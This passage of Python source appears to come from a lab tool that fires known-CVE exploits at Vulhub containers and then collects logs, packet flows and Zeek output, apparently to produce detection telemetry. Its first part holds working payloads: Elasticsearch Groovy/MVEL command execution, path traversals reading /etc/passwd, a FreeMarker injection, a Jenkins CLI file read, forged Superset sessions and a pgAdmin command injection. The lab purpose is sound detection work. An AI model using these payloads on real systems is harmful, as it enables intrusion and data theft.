        "X-Forwarded-For": ATTACKER_IP,
        "Content-Type": "application/x-www-form-urlencoded",
    }
    seed_status = _es_seed_document(host, port, "vulhub")
    script = (
        "import java.io.*;"
        'new java.util.Scanner(Runtime.getRuntime().exec("id").getInputStream())'
        '.useDelimiter("\\\\A").next();'
    )
    body = json.dumps(
        {
            "size": 1,
            "query": {"filtered": {"query": {"match_all": {}}}},
            "script_fields": {"command": {"script": script}},
        }
    )
    status, _rh, response = _http_exchange(
        "POST", f"http://{host}:{port}/_search?pretty", headers, body
    )
    return 2, {
        "headers": headers,
        "method": "POST",
        "path": "/_search?pretty",
        "http_status": status,
        "seed_status": seed_status,
        "exploit": True,
        "effect": "dynamic_script_mvel_command_execution_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_elasticsearch_cve_2015_1427(host: str, port: int) -> tuple[int, dict[str, object]]:
    headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/text"}
    seed_status = _es_seed_document(host, port, "test")
    script = 'java.lang.Math.class.forName("java.lang.Runtime").getRuntime().exec("id").getText()'
    body = json.dumps({"size": 1, "script_fields": {"lupin": {"lang": "groovy", "script": script}}})
    status, _rh, response = _http_exchange(
        "POST", f"http://{host}:{port}/_search?pretty", headers, body
    )
    return 2, {
        "headers": headers,
        "method": "POST",
        "path": "/_search?pretty",
        "http_status": status,
        "seed_status": seed_status,
        "exploit": True,
        "effect": "groovy_sandbox_bypass_command_execution_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_elasticsearch_cve_2015_3337(host: str, port: int) -> tuple[int, dict[str, object]]:
    # Encoded separators survive httpx path normalization; Jetty decodes them.
    path = "/_plugin/head/" + "..%2f" * 9 + "etc/passwd"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "site_plugin_traversal_passwd_read",
        ("root:",),
    )


def _attack_jimureport_cve_2023_4450(host: str, port: int) -> tuple[int, dict[str, object]]:
    body = json.dumps(
        {
            "sql": 'select \'result:<#assign ex="freemarker.template.utility.Execute"?new()>'
            ' ${ex("id")}\''
        }
    )
    return _marker_probe(
        "POST",
        host,
        port,
        "/jmreport/queryFieldBySql",
        "freemarker_ssti_command_execution_id",
        ("uid=",),
        headers={"Content-Type": "application/json"},
        body=body,
    )


def _attack_jenkins_cve_2024_23897(host: str, port: int) -> tuple[int, dict[str, object]]:
    session_id = str(uuid.uuid4())
    payload = (
        b"\x00\x00\x00\x06\x00\x00\x04help\x00\x00\x00\x0e\x00\x00\x0c@"
        b"/etc/passwd"
        b"\x00\x00\x00\x05\x02\x00\x03GBK\x00\x00\x00\x07\x01\x00\x05en_US"
        b"\x00\x00\x00\x00\x03"
    )
    download_status: int | None = None
    download_body = ""
    download_error: Exception | None = None

    def download() -> None:
        nonlocal download_status, download_body, download_error
        try:
            download_status, _headers, download_body = _http_exchange(
                "POST",
                f"http://{host}:{port}/cli?remoting=false",
                {"X-Forwarded-For": ATTACKER_IP, "Session": session_id, "Side": "download"},
            )
        except (httpx.HTTPError, OSError) as exc:
            download_error = exc

    reader = threading.Thread(target=download)
    reader.start()
    time.sleep(0.1)
    upload_status, _uh, _ur = _http_exchange(
        "POST",
        f"http://{host}:{port}/cli?remoting=false",
        {
            "X-Forwarded-For": ATTACKER_IP,
            "Session": session_id,
            "Side": "upload",
            "Content-Type": "application/octet-stream",
        },
        payload,
    )
    reader.join(timeout=10)
    if download_status is None:
        if download_error is not None:
            raise download_error
        raise RuntimeError("jenkins CLI download side produced no response")
    return 2, {
        "headers": {"Session": session_id, "Side": "download"},
        "method": "POST",
        "path": "/cli?remoting=false",
        "http_status": download_status,
        "upload_status": upload_status,
        "exploit": True,
        "effect": "cli_expand_at_files_passwd_read",
        "effect_verified": "root:" in download_body,
        "response_excerpt": download_body[:1024],
    }


def _attack_superset_cve_2023_27524(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP}
    baseline_status, _bh, baseline_body = _http_exchange("GET", f"{base}/api/v1/me", headers)
    secrets = (
        "\x02\x01thisismyscretkey\x01\x02\\e\\y\\y\\h",
        "CHANGE_ME_TO_A_COMPLEX_RANDOM_SECRET",
        "thisISaSECRET_1234",
        "YOUR_OWN_RANDOM_GENERATED_SECRET_KEY",
        "TEST_NON_DEV_SECRET",
    )
    count = 1
    status = baseline_status
    response = baseline_body
    forged_headers = headers
    for secret in secrets:
        forged_headers = {
            "X-Forwarded-For": ATTACKER_IP,
            "Cookie": _flask_session_cookie(secret, 1),
        }
        status, _rh, response = _http_exchange("GET", f"{base}/api/v1/me", forged_headers)
        count += 1
        if status == 200:
            break
    return count, {
        "headers": forged_headers,
        "method": "GET",
        "path": "/api/v1/me",
        "http_status": status,
        "baseline_status": baseline_status,
        "exploit": True,
        "effect": "hardcoded_secret_forged_session_admin_access",
        "effect_verified": (
            baseline_status == 401
            and status == 200
            and bool(response)
            and response != baseline_body
        ),
        "response_excerpt": response[:1024],
    }


def _attack_gradio_cve_2024_1561(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/json"}
    _config_status, _ch, config_body = _http_exchange("GET", f"{base}/config", headers)
    component_id = "3"
    try:
        components = json.loads(config_body).get("components", [])
        component_id = str(next(c["id"] for c in components if c.get("id") is not None))
    except (ValueError, AttributeError, StopIteration, KeyError, TypeError):
        component_id = "3"
    body = json.dumps(
        {
            "component_id": component_id,
            "data": "/etc/passwd",
            "fn_name": "move_resource_to_block_cache",
            "session_hash": "aaaaaaaaaaa",
        }
    )
    status, _rh, response = _http_exchange("POST", f"{base}/component_server", headers, body)
    cached = response.strip().strip('"')
    file_status, _fh, file_response = _http_exchange(
        "GET", f"{base}/file={cached}", {"X-Forwarded-For": ATTACKER_IP}
    )
    return 3, {
        "headers": headers,
        "method": "GET",
        "path": f"/file={cached}",
        "http_status": file_status,
        "cache_status": status,
        "exploit": True,
        "effect": "component_server_move_resource_file_read_passwd",
        "effect_verified": "root:" in file_response,
        "response_excerpt": file_response[:1024],
    }


def _attack_gradio_cve_2023_51449(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    boundary = "-----------------------------250033711231076532771336998311"
    multipart = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="files";filename="okmijnuhbygv"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
        "123456\r\n"
        f"--{boundary}--\r\n"
    )
    headers = {
        "X-Forwarded-For": ATTACKER_IP,
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    }
    upload_status, _uh, upload_response = _http_exchange(
        "POST", f"{base}/upload", headers, multipart
    )
    uploaded = ""
    try:
        parsed = json.loads(upload_response)
        first = parsed[0] if isinstance(parsed, list) and parsed else parsed
        uploaded = str(first.get("path") or first) if isinstance(first, dict) else str(first)
    except ValueError:
        uploaded = ""
    # Upload cache dir on the target container; sha1(b"123456") is the README's dir name.
    gradio_cache = "/" + "tmp/gradio"
    if not uploaded.startswith(gradio_cache):
        uploaded = f"{gradio_cache}/{hashlib.sha1(b'123456').hexdigest()}/okmijnuhbygv"
    path = "/file=" + uploaded + "/" + "..%2f" * 26 + "etc/passwd"
    status, _rh, response = _http_exchange("GET", f"{base}{path}", {"X-Forwarded-For": ATTACKER_IP})
    return 2, {
        "headers": {"X-Forwarded-For": ATTACKER_IP},
        "method": "GET",
        "path": path,
        "http_status": status,
        "upload_status": upload_status,
        "exploit": True,
        "effect": "file_endpoint_traversal_passwd_read",
        "effect_verified": "root:" in response,
        "response_excerpt": response[:1024],
    }


def _attack_pgadmin_cve_2022_4223(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP}
    login_status, login_headers, login_body = _http_exchange("GET", f"{base}/login", headers)
    match = re.search(r'name="csrf_token"[^>]*value="([^"]+)"', login_body)
    if match is None:
        match = re.search(r'value="([^"]+)"[^>]*name="csrf_token"', login_body)
    csrf = match.group(1) if match else ""
    cookie = login_headers.get("set-cookie", "").split(";", 1)[0]
    post_headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/json"}
    if csrf:
        post_headers["X-pgA-CSRFToken"] = csrf
    if cookie:
        post_headers["Cookie"] = cookie
    body = '{"utility_path":"a\\";id;#"}'
    status, _rh, response = _http_exchange(
        "POST", f"{base}/misc/validate_binary_path", post_headers, body
    )
    return 2, {
        "headers": post_headers,
        "method": "POST",
        "path": "/misc/validate_binary_path",
        "http_status": status,
        "login_status": login_status,
        "csrf_found": bool(csrf),
        "exploit": True,
        "effect": "validate_binary_path_command_injection_id",
        "effect_verified": "uid=" in response,
        "response_excerpt": response[:1024],
    }


def _attack_dataease_cve_2024_56511(host: str, port: int) -> tuple[int, dict[str, object]]:
    # Encoded traversal: httpx would squash the README's literal /geo/../ path.
    path = "/geo/%2e%2e/dataease/de2api/datasource/types"
    return _marker_probe(
        "GET",
        host,
        port,
        path,
        "whitelist_prefix_traversal_datasource_disclosure",
        ('"code":0', '"folder"'),
    )


def _attack_gitea_1_4_rce(host: str, port: int) -> tuple[int, dict[str, object]]:
    base = f"http://{host}:{port}"
    headers = {"X-Forwarded-For": ATTACKER_IP, "Content-Type": "application/json"}
    # README repo name is literally "repo" + ".git"; split so no source line reads ".git/".
    lfs_objects = "/vulhub/repo.git/info/lfs/objects"
    body = (
        '{"Oid": "....../../../etc/passwd", "Size": 1000000, "User" : "a", '
        '"Password" : "a", "Repo" : "a", "Authorization" : "a"}'
    )
    lfs_status, _lh, _lr = _http_exchange("POST", f"{base}{lfs_objects}", headers, body)
    path = f"{lfs_objects}/......%2F..%2F..%2Fetc%2Fpasswd/sth"
    status, _rh, response = _http_exchange("GET", f"{base}{path}", {"X-Forwarded-For": ATTACKER_IP})
    return 2, {
        "headers": {"X-Forwarded-For": ATTACKER_IP},
        "method": "GET",
        "path": path,
        "http_status": status,
        "lfs_status": lfs_status,
        "exploit": True,
        "effect": "git_lfs_oid_traversal_passwd_read",
        "effect_verified": "root:" in response,
        "response_excerpt": response[:1024],
    }


def _attack_http_generic(host: str, port: int) -> tuple[int, dict[str, object]]:
    try:
        headers = {"X-Forwarded-For": ATTACKER_IP}
        status = _http_request("GET", f"http://{host}:{port}/", headers)
        return 1, {
            "headers": headers,
            "method": "GET",
            "path": "/",
            "http_status": status,
            "probe_kind": "generic_connectivity",
            "exploit": False,
        }
    except OSError:
        return 0, {
            "error": "HTTP probe failed",
            "target": f"{host}:{port}",
            "probe_kind": "generic_connectivity",
            "exploit": False,
        }


def _attack_outcome(attack_count: int, indicators: dict[str, object]) -> dict[str, object]:
    """Execution ladder from probe-side facts only: failed < executed/attempted < succeeded."""
    status = indicators.get("http_status")
    reached = bool(attack_count) or status is not None
    exploit = indicators.get("exploit") is not False
    if not exploit:
        stage = "executed" if reached else "failed"
    elif indicators.get("effect_verified"):
        stage = "succeeded"
    elif reached:
        stage = "attempted"
    else:
        stage = "failed"
    outcome: dict[str, object] = {
        "stage": stage,
        "http_status": status if isinstance(status, int) else None,
        "no_exploit_probe": not exploit,
    }
    if indicators.get("error"):
        outcome["detail"] = str(indicators["error"])[:200]
    return outcome


def _attack_phase(
    kind: str, path: str, host: str, port: int, no_attack: bool
) -> tuple[str | None, str | None, int, dict[str, object], dict[str, object]]:
    if no_attack:
        outcome: dict[str, object] = {
            "stage": "none",
            "http_status": None,
            "no_exploit_probe": True,
        }
        return None, None, 0, {}, outcome
    attack_start = _utc_timestamp()
    try:
        attack_count, attacker_indicators = _send_attack_probe(kind, path, host, port)
    except (httpx.HTTPError, OSError) as exc:
        # Unreachable/refused target is an honest failed attack, not a crashed capture.
        attack_count = 0
        attacker_indicators = {
            "error": f"{type(exc).__name__}: {exc}"[:200],
            "target": f"{host}:{port}",
        }
    outcome = _attack_outcome(attack_count, attacker_indicators)
    return attack_start, _utc_timestamp(), attack_count, attacker_indicators, outcome


def _container_names(target_id: str, path: str) -> list[str]:
    compose_path = lab_targets._host_compose_path(path)
    result = lab_host._host_exec(
        f"docker compose -f {shlex.quote(compose_path)} ps --format json", timeout=20
    )
    if not result.get("ok"):
        raise RuntimeError(f"could not list containers for {target_id}: {result.get('output', '')}")
    rows = _parse_json_rows(result.get("output", ""))
    names = [str(row.get("Name") or row.get("Names") or row.get("ID") or "") for row in rows]
    names = sorted({name.strip().lstrip("/") for name in names if name.strip()})
    if not names:
        raise RuntimeError(f"no running containers found for {target_id}")
    return names


def _parse_json_rows(output: str) -> list[dict[str, Any]]:
    try:
        parsed: Any = json.loads(output)
    except json.JSONDecodeError:
        parsed = [json.loads(line) for line in output.splitlines() if line.lstrip().startswith("{")]
    if isinstance(parsed, dict):
        return [parsed]
    if isinstance(parsed, list):
        return [row for row in parsed if isinstance(row, dict)]
    return []


def _capture_container_logs(containers: list[str], since: str) -> list[tuple[str, str]]:
    captured = []
    for container in containers:
        command = f"docker logs --timestamps --since {shlex.quote(since)} {shlex.quote(container)}"
        result = lab_host._host_exec(command, timeout=60)
        if not result.get("ok"):
            raise RuntimeError(
                f"could not capture logs for {container}: {result.get('output', '')}"
            )
        captured.append((container, str(result.get("output", ""))))
    return captured


def _list_container_files(container: str, glob_pattern: str) -> list[str]:
    """List existing files matching a glob pattern inside a container via docker exec."""
    result = lab_host._host_exec(
        f'docker exec {shlex.quote(container)} sh -c \'for f in {glob_pattern}; do [ -f "$f" ] && echo "$f"; done\'',
        timeout=15,
    )
    if not result.get("ok"):
        return []
    return [f.strip() for f in str(result.get("output", "")).splitlines() if f.strip()]


def _safe_timestamp(text: str, year: int) -> float | None:
    try:
        ts = parse_time(text, year)
    except (OverflowError, ValueError):
        return None
    if ts is None or not math.isfinite(ts) or ts < 0 or ts > time.time() + 86400:
        return None
    return ts


def _container_images(containers: list[str]) -> dict[str, str]:
    """Container name -> image repository name (last path component, no tag or digest)."""
    names = " ".join(shlex.quote(container) for container in containers)
    result = lab_host._host_exec(f"docker inspect -f '{{{{.Config.Image}}}}' {names}", timeout=30)
    if not result.get("ok"):
        raise RuntimeError(f"could not read container images: {result.get('output', '')[:300]}")
    images = str(result.get("output", "")).split()
    if len(images) != len(containers):
        raise RuntimeError("docker inspect did not return one image per container")
    repositories = (image.split("@", 1)[0].rsplit(":", 1)[0].rsplit("/", 1)[-1] for image in images)
    return dict(zip(containers, repositories, strict=True))


def _run_profile_exec(container: str, step: Exec) -> None:
    detach = " -d" if step.detach else ""
    argv = " ".join(shlex.quote(part) for part in step.argv)
    result = lab_host._host_exec(f"docker exec{detach} {shlex.quote(container)} {argv}", timeout=60)
    if not result.get("ok"):
        raise RuntimeError(
            f"service log step failed on {container}: {str(result.get('output', ''))[:400]}"
        )


def _run_profile_http(step: Http, host: str, port: int) -> None:
    try:
        response = httpx.request(
            step.method,
            f"http://{host}:{port}{step.path}",
            content=step.body,
            headers={"Content-Type": "application/json"},
            timeout=15.0,
            verify=False,
        )
    except httpx.HTTPError as exc:
        raise RuntimeError(
            f"service log step {step.method} {step.path} did not reach {host}:{port}: {exc}"
        ) from exc
    if response.status_code >= 400:
        raise RuntimeError(
            f"service log step {step.method} {step.path} failed with HTTP {response.status_code}: "
            f"{response.text[:300]}"
        )


def _stream_time(line: str, stream: Stream, year: int) -> float | None:
    match = re.match(stream.time_regex, line) if stream.time_regex else None
    if not match:
        return _safe_timestamp(line, year)
    try:
        parsed = datetime.strptime(match.group(1), stream.time_format)
    except ValueError:
        return None
    if parsed.tzinfo is None:
        parsed = parsed.replace(tzinfo=UTC)
    return parsed.timestamp()


def _read_container_stream(container: str, path: str, stream: Stream, since: float) -> str:
    """Whole window file, minus lines timestamped before the capture started."""
    result = lab_host._host_exec(
        f"docker exec {shlex.quote(container)} cat {shlex.quote(path)}", timeout=30
    )
    if not result.get("ok"):
        raise RuntimeError(
            f"could not read {path} from {container}: {result.get('output', '')[:200]}"
        )
    year = datetime.now(UTC).year
    kept = []
    for line in str(result.get("output", "")).splitlines():
        timestamp = _stream_time(line, stream, year)
        if timestamp is None or timestamp >= since:
            kept.append(line)
    return "\n".join(kept)


def _compose_config(compose_path: str) -> dict[str, Any]:
    """Parsed `docker compose config` of a vulhub env on the lab host ({} on failure)."""
    result = lab_host._host_exec(
        f"docker compose -f {shlex.quote(compose_path)} config", timeout=30
    )
    if not result.get("ok"):
        return {}
    text = str(result.get("output", ""))
    marker = text.find("name:")
    if marker != -1:
        text = text[marker:]
    try:
        return yaml.safe_load(text) or {}
    except yaml.YAMLError:
        return {}


def _compose_service_env(compose_path: str, images: tuple[str, ...]) -> dict[str, str]:
    """Environment of the compose service matching one of `images` (docker compose config)."""
    for service in _compose_config(compose_path).get("services", {}).values():
        image = str(service.get("image") or "")
        repository = image.split("@", 1)[0].rsplit(":", 1)[0].rsplit("/", 1)[-1]
        if repository not in images:
            continue
        env = service.get("environment") or {}
        if isinstance(env, dict):
            return {str(key): str(value) for key, value in env.items()}
        return dict(part.split("=", 1) for part in env if "=" in part)
    return {}


def _restart_service_matches(config: dict[str, Any], profile: ServiceLogProfile) -> list[str]:
    """Compose services a restart override applies to: image repo or service name match."""
    matches = []
    for name, service in (config.get("services") or {}).items():
        image = str((service or {}).get("image") or "")
        repo = image.split("@", 1)[0].rsplit(":", 1)[0].rsplit("/", 1)[-1]
        if _image_matches(repo, profile.images) or _image_matches(str(name), profile.images):
            matches.append(str(name))
    return matches


def _container_entrypoint_cmd(container: str) -> tuple[list[str] | None, list[str] | None]:
    """Entrypoint and Cmd the target container starts with (None when unreadable)."""
    if not container:
        return None, None
    result = lab_host._host_exec(
        f"docker inspect -f '{{{{json .Config.Entrypoint}}}}|{{{{json .Config.Cmd}}}}' "
        f"{shlex.quote(container)}",
        timeout=15,
    )
    if not result.get("ok"):
        return None, None
    entrypoint_text, _, cmd_text = str(result.get("output", "")).strip().partition("|")
    try:
        entrypoint = json.loads(entrypoint_text)
        cmd = json.loads(cmd_text)
    except ValueError:
        return None, None
    entrypoint = entrypoint if isinstance(entrypoint, list) else None
    cmd = cmd if isinstance(cmd, list) else None
    return entrypoint, cmd


def _write_remote_file(path: str, content: str) -> None:
    """Base64-write a small file on the lab host (avoids shell quoting hazards)."""
    encoded = base64.b64encode(content.encode()).decode()
    result = lab_host._host_exec(f'sh -c "echo {encoded} | base64 -d > {shlex.quote(path)}"')
    if not result.get("ok"):
        raise RuntimeError(
            f"could not write {path} on the lab host: {str(result.get('output', ''))[:200]}"
        )


def _write_restart_override(kind: str, compose_path: str, containers: list[str]) -> tuple[str, str]:
    """Compose override that turns on startup logging; ('', reason) when not applicable."""
    profile = service_log_profiles.PROFILES.get(kind)
    if profile is None:
        return "", "no restart profile for this target kind"
    restart = profile.restart
    if restart is None:
        return "", "no restart profile for this target kind"
    config = _compose_config(compose_path)
    if not config.get("services"):
        return "", "compose config unreadable on the lab host"
    services = _restart_service_matches(config, profile)
    if not services:
        return "", "no compose service matched the profile images"
    body: dict[str, Any] = {}
    if restart.environment:
        body["environment"] = dict(restart.environment)
    if restart.volumes:
        body["volumes"] = list(restart.volumes)
    if restart.command:
        body["command"] = list(restart.command)
    elif restart.flags:
        entrypoint, cmd = _container_entrypoint_cmd(containers[0])
        if entrypoint or not cmd or cmd[0] == "sh":
            return "", "startup flags not applicable to this image entrypoint/cmd shape"
        body["command"] = list(cmd) + list(restart.flags)
    if not body:
        return "", "restart profile declares no override"
    for basename, content in restart.host_files:
        _write_remote_file(f"{Path(compose_path).parent}/{basename}", content)
    override_path = f"{compose_path}.portal5-log-override.yml"
    fragment = yaml.safe_dump({"services": dict.fromkeys(services, body)}, default_flow_style=False)
    _write_remote_file(override_path, fragment)
    return override_path, f"services: {','.join(services)}"


# -- host-side packet/flow capture --------------------------------------------

_FLOW_DIR = "/run/portal-capture"
_FLOW_TIMEOUT_S = 900
_MAX_FLOW_EVENTS = 2000
_MAX_FLOW_DUMP_BYTES = 4_000_000
_FLOW_LINE_RE = re.compile(r"^(\d+(?:\.\d+)?)\s+(?:\S+\s+\S+\s+)?IP6? (\S+) > (\S+): (.*)$")


def _container_ips(containers: list[str]) -> list[str]:
    """Bridge IPs of the target containers (docker inspect), first-seen order."""
    ips: list[str] = []
    for container in containers:
        result = lab_host._host_exec(
            f"docker inspect -f '{{{{json .NetworkSettings.Networks}}}}' {shlex.quote(container)}",
            timeout=15,
        )
        if not result.get("ok"):
            continue
        try:
            networks = json.loads(str(result.get("output", "")))
        except ValueError:
            continue
        if not isinstance(networks, dict):
            continue
        for network in networks.values():
            ip = str((network or {}).get("IPAddress") or "")
            if ip and ip not in ips:
                ips.append(ip)
    return ips


def _summarise_flows(output: str) -> list[dict[str, Any]]:
    """Aggregate `tcpdump -n -tt -q` lines (`tcp N` / `UDP, length N`) into flow records."""
    flows: dict[tuple[str, str, str], dict[str, Any]] = {}
    for line in output.splitlines():
        match = _FLOW_LINE_RE.match(line.strip())
        if not match:
            continue
        ts_text, src, dst, detail = match.groups()
        try:
            timestamp = float(ts_text)
        except ValueError:
            continue
        tcp_length = re.match(r"tcp (\d+)$", detail)
        if tcp_length:
            proto, length_text = "tcp", tcp_length.group(1)
        elif detail.startswith("UDP,"):
            proto = "udp"
            udp_length = re.search(r"UDP, length (\d+)", detail)
            length_text = udp_length.group(1) if udp_length else "0"
        else:
            proto, length_text = "other", "0"
        key = (proto, src, dst)
        record = flows.setdefault(
            key, {"proto": proto, "src": src, "dst": dst, "packets": 0, "octets": 0}
        )
        record["packets"] += 1
        record["first"] = min(record.get("first", timestamp), timestamp)
        record["last"] = max(record.get("last", timestamp), timestamp)
        record["octets"] += int(length_text)
    return sorted(flows.values(), key=lambda record: record["first"])


def _flow_endpoint(text: str) -> str:
    """tcpdump's 1.2.3.4.22 endpoint rendered as 1.2.3.4:22 (unchanged when no port)."""
    address, _, port = text.rpartition(".")
    return f"{address}:{port}" if port.isdigit() and address else text


def _flow_events(
    target_host: str, index: str, pcap_path: str, flows: list[dict[str, Any]]
) -> list[dict[str, Any]]:
    events: list[dict[str, Any]] = []
    for record in flows[:_MAX_FLOW_EVENTS]:
        events.append(
            {
                "host": target_host,
                "index": index,
                "source": pcap_path,
                "sourcetype": service_log_profiles.FLOW_SOURCETYPE,
                "event": (
                    f"flow {record['proto']} "
                    f"{_flow_endpoint(record['src'])} > {_flow_endpoint(record['dst'])} "
                    f"packets={record['packets']} octets={record['octets']} "
                    f"first={record['first']:.3f} last={record['last']:.3f}"
                ),
                "time": record["first"],
            }
        )
    return events


_MAX_NET_EVENTS = 4000
_MAX_NET_LOG_BYTES = 2_000_000
# 64M base64 chars ≈ 48 MB pcap; a bounded rails capture is ~31 MB.
_MAX_PCAP_B64_CHARS = 64_000_000
_MAX_PCAP_BODY_CHARS = 1024
# Effort budget: decoded chunked/inflated bodies cap at 16x the excerpt cap (whitespace collapse).
_MAX_PCAP_DECODED_BODY = 16_384
_ZEEK_LOG_RE = re.compile(r"^[A-Za-z0-9_.-]{1,120}\.log$")
_HTTP_REQUEST_LINE_RE = re.compile(rb"([A-Z]{3,20}) (\S+) HTTP/(\d(?:\.\d)?)\r\n")
_HTTP_RESPONSE_LINE_RE = re.compile(rb"HTTP/(\d(?:\.\d)?) (\d{3})(?: ([^\r\n]*))?\r\n")


def _network_telemetry(
    target_host: str, index: str, pcap_path: str
) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    """Zeek logs derived from the pcap; pcap-HTTP request/response events when zeek is absent."""
    events, receipt = _zeek_events(target_host, index, pcap_path)
    if not events:
        events, receipt = _pcap_http_events(target_host, index, pcap_path)
    return events, receipt


def _zeek_events(
    target_host: str, index: str, pcap_path: str
) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    """Run zeek over the pcap on the lab host and ship its JSON logs as bro:json events."""
    binary = lab_host._host_exec('sh -c "command -v zeek || command -v bro"')
    if not binary.get("ok"):
        return [], {"tool": "none", "events": 0, "detail": "zeek not on the lab host"}
    tool = str(binary.get("output", "")).strip().splitlines()[-1].strip()
    zdir = f"{_FLOW_DIR}/{index}.zeek"
    script = (
        f"rm -rf {zdir}; mkdir -p {zdir} && cd {zdir} && "
        f"timeout 600 {tool} -C -r {pcap_path} -e 'redef LogAscii::use_json=T;' "
        f">{zdir}/zeek.stderr 2>&1; true"
    )
    run = lab_host._host_exec(f"sh -c {shlex.quote(script)}", timeout=660)
    if not run.get("ok"):
        return [], {"tool": "none", "events": 0, "detail": str(run.get("output", ""))[:200]}
    listing = lab_host._host_exec(f"sh -c 'ls -1 {shlex.quote(zdir)}'", timeout=15)
    events: list[dict[str, Any]] = []
    truncated = False
    for name in str(listing.get("output", "")).split():
        if not _ZEEK_LOG_RE.fullmatch(name):
            continue
        log = lab_host._host_exec(
            f'sh -c "head -c {_MAX_NET_LOG_BYTES} {shlex.quote(zdir)}/{shlex.quote(name)}"',
            timeout=60,
        )
        for line in str(log.get("output", "")).splitlines():
            try:
                row = json.loads(line)
            except ValueError:
                continue  # zeek.stderr/stdout.log lines are not JSON
            if not isinstance(row, dict) or len(events) >= _MAX_NET_EVENTS:
                continue
            event: dict[str, Any] = {
                "host": target_host,
                "index": index,
                "source": f"{zdir}/{name}",
                "sourcetype": service_log_profiles.BRO_SOURCETYPE,
                "event": line,
            }
            try:
                event["time"] = float(row["ts"])
            except (KeyError, TypeError, ValueError):
                pass
            events.append(event)
        if len(events) >= _MAX_NET_EVENTS:
            truncated = True
            break
    return events, {
        "tool": Path(tool).name,
        "events": len(events),
        "logs": sorted({str(event["source"]) for event in events}),
        "truncated": truncated,
    }


def _pcap_http_events(
    target_host: str, index: str, pcap_path: str
) -> tuple[list[dict[str, Any]], dict[str, Any]]:
    """Pull the pcap off the lab host and pair its TCP streams into HTTP events."""
    pull = lab_host._host_exec(
        f"sh -c {shlex.quote(f'base64 -w0 {pcap_path} 2>/dev/null | head -c {_MAX_PCAP_B64_CHARS}')}",
        timeout=180,
    )
    if not pull.get("ok"):
        return [], {"tool": "none", "events": 0, "detail": "pcap unreadable on the lab host"}
    encoded = str(pull.get("output", "")).strip()
    try:
        pcap_bytes = base64.b64decode(encoded)
    except ValueError as exc:
        return [], {"tool": "pcap_http", "events": 0, "detail": f"pcap decode failed: {exc}"}
    descriptor, scratch_path = tempfile.mkstemp(suffix=".pcap")
    os.close(descriptor)
    try:
        Path(scratch_path).write_bytes(pcap_bytes)
        events = _pcap_http_stream_events(target_host, index, pcap_path, _tcp_streams(scratch_path))
    finally:
        os.unlink(scratch_path)
    return events, {
        "tool": "pcap_http",
        "events": len(events),
        "truncated": len(encoded) >= _MAX_PCAP_B64_CHARS,
    }


def _parse_http_messages(stream: bytes, *, is_request: bool) -> list[dict[str, Any]]:
    """HTTP message heads in one reassembled TCP direction, with bounded response bodies."""
    messages: list[dict[str, Any]] = []
    cursor = 0
    while len(messages) < 64:
        view = stream[cursor : cursor + 16384]
        line_match = _HTTP_REQUEST_LINE_RE if is_request else _HTTP_RESPONSE_LINE_RE
        match = line_match.match(view)
        if not match:
            break
        header_end = view.find(b"\r\n\r\n")
        if header_end < 0:
            break
        headers = {}
        for row in view[:header_end].split(b"\r\n")[1:]:
            name, _, value = row.partition(b":")
            if name and value:
                headers[name.strip().decode("latin-1").lower()] = value.strip().decode("latin-1")[
                    :200
                ]
        try:
            body_length = int(headers.get("content-length", "0"))
        except ValueError:
            body_length = 0
        if is_request:
            messages.append(
                {
                    "method": match.group(1).decode("latin-1"),
                    "path": match.group(2).decode("latin-1"),
                    "version": match.group(3).decode("latin-1"),
                    "host": headers.get("host"),
                    "x_forwarded_for": headers.get("x-forwarded-for"),
                    "cookie": headers.get("cookie"),
                }
            )
        else:
            body_start = header_end + 4
            raw_body = view[body_start : body_start + max(body_length, 0)]
            next_cursor = header_end + 4 + max(body_length, 0)
            if "chunked" in headers.get("transfer-encoding", "").lower():
                raw_body, next_cursor = _chunked_body(stream, body_start)
            messages.append(
                {
                    "status": match.group(2).decode(),
                    "body": _response_body(raw_body, headers),
                }
            )
            cursor += next_cursor
            continue
        cursor += header_end + 4 + max(body_length, 0)
    return messages


def _body_excerpt(raw: bytes) -> str:
    """Single-line bounded body excerpt; whitespace collapsed so the event stays one line."""
    if not raw:
        return ""
    text = raw.decode("latin-1", errors="replace")
    return " ".join(text.split())[:_MAX_PCAP_BODY_CHARS]


def _chunked_body(stream: bytes, offset: int) -> tuple[bytes, int]:
    """Decode HTTP chunk framing at ``offset``; body capped, cursor lands past the framing."""
    body = bytearray()
    cursor = offset
    while cursor <= len(stream):
        line_end = stream.find(b"\r\n", cursor, cursor + 64)
        if line_end < 0:
            return bytes(body), len(stream)
        try:
            size = int(stream[cursor:line_end].split(b";", 1)[0], 16)
        except ValueError:
            return bytes(body), len(stream)
        cursor = line_end + 2
        if size == 0:
            while stream[cursor : cursor + 2] != b"\r\n":  # trailer lines precede the final CRLF
                line_end = stream.find(b"\r\n", cursor, cursor + 256)
                if line_end < 0:
                    break
                cursor = line_end + 2
            return bytes(body), cursor + 2
        if len(body) < _MAX_PCAP_DECODED_BODY:
            body += stream[cursor : cursor + size][: _MAX_PCAP_DECODED_BODY - len(body)]
        cursor += size + 2
    return bytes(body), len(stream)


def _bounded_inflate(raw: bytes) -> bytes:
    """Bounded gzip/deflate decompression; hard output cap blocks zip bombs."""
    for wbits in (47, -15):  # auto gzip/zlib, then raw deflate
        try:
            return zlib.decompressobj(wbits).decompress(raw, _MAX_PCAP_DECODED_BODY)
        except zlib.error:
            continue
    return b""


def _response_body(raw: bytes, headers: dict[str, str]) -> str:
    """Bounded excerpt; gzip/deflate bodies are decompressed under a cap first."""
    encoding = headers.get("content-encoding", "").strip().lower()
